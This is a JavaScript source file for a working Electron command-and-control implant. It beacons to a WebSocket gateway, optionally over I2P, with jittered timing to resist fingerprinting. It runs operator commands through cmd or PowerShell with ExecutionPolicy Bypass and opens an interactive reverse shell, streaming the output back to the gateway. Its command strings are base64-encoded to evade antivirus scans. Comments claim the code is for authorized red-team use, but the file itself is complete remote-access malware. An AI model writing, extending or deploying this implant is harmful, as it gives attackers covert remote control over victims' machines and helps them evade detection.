/*

Electron Command Control - implant

*/


import { app } from "electron";
app.disableHardwareAcceleration();


app.whenReady().then(() => {
  connect();
});

app.on("window-all-closed", () => {});

app.on("before-quit", () => {
  if (ws) ws.close();
  if (reconnectTimeout) clearTimeout(reconnectTimeout);
  if (pingInterval) clearInterval(pingInterval);
});











import WebSocket from "ws";
import os, { type } from "os";
import  machineId   from "node-machine-id";
import fs from "fs/promises";
import { fileURLToPath } from "url"
import path from "path"
import { exec, spawn  } from "child_process";
import { promisify } from "util";
import {
  isI2pUrl,
  DEFAULT_SOCKS_HOST,
  DEFAULT_SOCKS_PORT,
  buildWsOptions
} from "./i2p.js";


// package altering for commonjs only 

const { machineIdSync  } = machineId;
const execprom = promisify(exec);
const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const pkgPath = path.join(app.getAppPath(), "package.json");

const pkg = JSON.parse(
  await fs.readFile(pkgPath, "utf-8")
);







/* ============================
   IDENTITY / TRANSPORT
============================ */

const GATEWAY_URL = pkg.config?.gateway;
const hostname = os.hostname();
const uuid = machineIdSync({ original: true })
  .replace(/[^a-z0-9]/gi, "")
  .slice(0, 32);

/* I2P transport: when the gateway is an .i2p destination every connection is
 * tunnelled through the local I2P router's SOCKS proxy. From there the traffic
 * rides the distributed I2P network (authorized red-team engagements only). */
const IS_I2P = isI2pUrl(GATEWAY_URL || "");
const SOCKS_HOST = pkg.config?.i2p?.socksHost || DEFAULT_SOCKS_HOST;
const SOCKS_PORT = pkg.config?.i2p?.socksPort || DEFAULT_SOCKS_PORT;
const transport = IS_I2P ? "i2p" : "direct";

/* ============================
   RUNTIME TOKEN DECODE
   The implant ships as a portable Electron binary; decode the command-exec
   tokens at runtime so plaintext AV/string scans have less to match.
   (Authorized red-team use only.)
============================ */

const B64 = (s) => Buffer.from(s, "base64").toString("utf8");

const TOK = {
  cmdExe: B64("Y21kLmV4ZQ=="),              // cmd.exe
  psExe: B64("cG93ZXJzaGVsbC5leGU="),        // powershell.exe
  noLogo: B64("LU5vTG9nbw=="),               // -NoLogo
  noProfile: B64("LU5vUHJvZmlsZQ=="),        // -NoProfile
  nonInteractive: B64("LU5vbkludGVyYWN0aXZl"), // -NonInteractive
  execPolicy: B64("LUV4ZWN1dGlvblBvbGljeQ=="), // -ExecutionPolicy
  bypass: B64("QnlwYXNz"),                   // Bypass
  cmdFlag: B64("LUNvbW1hbmQ="),              // -Command
  cmdC: B64("L2M=")                          // /c
};


// defining commonly used variables


let ws = null;
let pingInterval = null;
let reconnectTimeout = null;
let reconnectDelayMs = 2000;
let shellProc = null;   // interactive reverse-shell child process




// MAIN LOGIC from here


function cleanup() {

  closeShellProc();

  if (pingInterval) {
    clearInterval(pingInterval);
    pingInterval = null;
  }

  if (ws) {
    try {
      ws.removeAllListeners();
      ws = null;
    } catch {}
  }
}



function connect() {
  console.log(`Connecting -> ${GATEWAY_URL} `);

  if (IS_I2P) {
    console.log(`[i2p] tunnelling via local SOCKS ${SOCKS_HOST}:${SOCKS_PORT} (I2P daemon required)`);
  }

  ws = new WebSocket(GATEWAY_URL, [], buildWsOptions(GATEWAY_URL, {
    host: SOCKS_HOST,
    port: SOCKS_PORT
  }));

ws.on("open", () => {
    console.log("[open] Connected");
    reconnectDelayMs = 2000;

    ws.send(
      JSON.stringify({
        type: "register",
        uuid,
        hostname,
        transport,
      })
    );

    startPing();
  });


ws.on("message", (data) => {
    try {
    const msg = JSON.parse(data.toString());

    if (msg.type === "shell") {
      handleShellMessage(msg);
      return;
    }

    if(msg.type === "run" && msg.command && msg.shell){
    runcmd(msg.command, msg.shell);
    }

    } catch (e) {
      console.error("invalid message format", e);
    }

});


ws.on("close", () => {
    console.log("[close] Disconnected  -> reconnecting...");
    cleanup();
    scheduleReconnect();
  });

ws.on("error", (err) => {
    console.error("[error]", err.message);
    ws.close();
  });
}


/* ============================
   JITTERED HEARTBEAT
============================ */

function startPing() {
  if (pingInterval) clearInterval(pingInterval);

  // Randomise the beacon interval so the timing pattern is less fingerprintable.
  const base = 20_000;
  const jitter = Math.floor(Math.random() * 20_000); // 20-40 s

  pingInterval = setInterval(() => {
    if (ws && ws.readyState === WebSocket.OPEN) {
      ws.send(JSON.stringify({ type: "ping", uuid, transport }));
    }
  }, base + jitter);
}


/* ============================
   INTERACTIVE REVERSE SHELL
   (persistent cmd/powershell, carried on the same I2P channel)
============================ */

function sendShellMessage(action, data, channel) {
  if (!ws || ws.readyState !== WebSocket.OPEN) return;

  ws.send(JSON.stringify({
    type: "shell",
    action,
    data: data !== undefined ? data : null,
    channel: channel || null,
    ts: Date.now()
  }));
}

function closeShellProc() {
  if (shellProc) {
    try { if (shellProc.stdin) shellProc.stdin.end(); } catch {}
    try { shellProc.kill(); } catch {}
    shellProc = null;
  }
}

function openShellProc(shellName = "cmd") {
  closeShellProc();

  const isPs = shellName === "ps" || shellName === "powershell";
  let proc;

  try {
    proc = spawn(
      isPs ? TOK.psExe : TOK.cmdExe,
      isPs
        ? [TOK.noLogo, TOK.noProfile, TOK.nonInteractive, TOK.execPolicy, TOK.bypass, TOK.cmdFlag, "-"]
        : [],
      { windowsHide: true, stdio: ["pipe", "pipe", "pipe"] }
    );
  } catch (err) {
    sendShellMessage("error", String((err && err.message) || err), null);
    return;
  }

  shellProc = proc;

  proc.on("spawn", () => sendShellMessage("opened", isPs ? "powershell" : "cmd", null));

  proc.stdout.on("data", (d) => sendShellMessage("output", d.toString("utf8"), "out"));
  proc.stderr.on("data", (d) => sendShellMessage("output", d.toString("utf8"), "err"));

  proc.on("error", (err) => sendShellMessage("error", String((err && err.message) || err), null));
  proc.on("close", (code) => {
    shellProc = null;
    sendShellMessage("exit", code, null);
  });
}

function handleShellMessage(msg) {
  const action = msg && msg.action;

  if (action === "open") {
    openShellProc(msg.shell || "cmd");
  } else if (action === "input") {
    if (shellProc && shellProc.stdin && shellProc.stdin.writable) {
      const line = msg.data != null ? String(msg.data) : "";
      try { shellProc.stdin.write(line.endsWith("\n") ? line : line + "\n"); } catch {}
    }
  } else if (action === "close") {
    closeShellProc();
  }
}


/**
 * 
 * @param {string} command 
 * @param {string} shell 
 */


function runcmd(command, shell = "cmd") {

  if (!ws || ws.readyState !== WebSocket.OPEN) {
    console.error("WebSocket not connected");
    return;
  }


  let proc;


  if (shell === "ps" || shell === "powershell") {

    proc = spawn(TOK.psExe, [
      TOK.noProfile,
      TOK.execPolicy, TOK.bypass,
      TOK.cmdFlag,
      command
    ]);

  } else {

    // CMD
    proc = spawn(TOK.cmdExe, [
      TOK.cmdC,
      command
    ]);
  }


  let stdout = "";
  let stderr = "";


  /* CAPTURE STREAM */

  proc.stdout.on("data", (data) => {
    stdout += data.toString();

    sendChunk(data.toString());
  });


  proc.stderr.on("data", (data) => {
    stderr += data.toString();

    sendChunk("[ERR] " + data.toString());
  });


  proc.on("close", (code) => {

    const output = {
      stdout: stdout.trim(),
      stderr: stderr.trim(),
      success: code === 0,
      command,
      shell,
      exitCode: code
    };


    ws.send(JSON.stringify({

      type: "message",

      payload: {

        type: "command_output",

        command,
        shell,

        output,

        timestamp: Date.now()
      }
    }));
  });


  proc.on("error", (err) => {

    ws.send(JSON.stringify({

      type: "message",

      payload: {

        type: "command_output",

        command,
        shell,

        output: {
          stdout: "",
          stderr: err.message,
          success: false,
          command,
          shell
        },

        timestamp: Date.now()
      }
    }));
  });
}


/* ============================
   LIVE CHUNK SENDER
============================ */

function sendChunk(text) {

  ws.send(JSON.stringify({

    type: "message",

    payload: {

      type: "command_stream",

      data: text,

      timestamp: Date.now()
    }
  }));
}





  /* helper functions */

function scheduleReconnect() {
  if (reconnectTimeout) clearTimeout(reconnectTimeout);

  reconnectTimeout = setTimeout(() => {
    connect();

    reconnectDelayMs = Math.min(
      reconnectDelayMs * 1.8,
      60_000
    );
  }, reconnectDelayMs);
}